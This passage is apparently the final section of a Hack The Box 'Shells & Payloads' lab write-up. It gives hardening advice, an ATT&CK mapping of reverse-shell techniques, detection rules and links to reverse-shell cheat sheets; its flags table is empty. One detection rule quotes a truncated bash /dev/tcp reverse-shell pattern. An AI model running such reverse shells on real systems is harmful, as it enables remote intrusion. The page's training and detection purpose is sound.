- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1059, T1071, T1027 |

| Common Weakness Enumerations | CWE-78, CWE-94 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1059 | Command and Scripting Interpreter | Execution | Reverse shells via Bash, PowerShell, Python, PHP, Perl, and Ruby |

| T1071 | Application Layer Protocol | Command and Control | Encrypted reverse shells over TLS (Socat, OpenSSL) |

| T1027 | Obfuscated Files or Information | Defense Evasion | Base64 encoded payloads and living-off-the-land reverse shell launchers |

### Identified Common Weakness Enumerations (CWE)

- [CWE-78 : Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)

- [CWE-94 : Improper Control of Generation of Code (‘Code Injection’)](https://cwe.mitre.org/data/definitions/94.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Monitor process lineage for interactive shells (`sh`, `bash`, `cmd`, `powershell`) whose parent process is a non-shell daemon or network worker.

- Detect unencrypted interactive terminal sequences (e.g., `sh -i >& /dev/tcp/...` or `whoami` strings) in raw network stream inspection.

- Enforce egress network filtering permitting only required outbound business ports, blocking non-standard outbound TCP/UDP connections.

## Authoritative References & Recommended Reading

- [HTB Academy: Shells & Payloads](https://academy.hackthebox.com/module/115) — Official Hack The Box curriculum track

- [RevShells: Interactive Reverse Shell Generator](https://www.revshells.com/) — Exhaustive repository of multi-language reverse shell one-liners

- [PayloadsAllTheThings: Reverse Shells](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md) — Technical reverse and bind shell tradecraft

- [Metasploit Docs — How to use msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html) — Metasploit payload compiler reference

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 15 - Vulnerability Assessment - Full Solutions
Next in series → HTB Labs: Part 17 - SQL Injection Fundamentals - Full Solutions
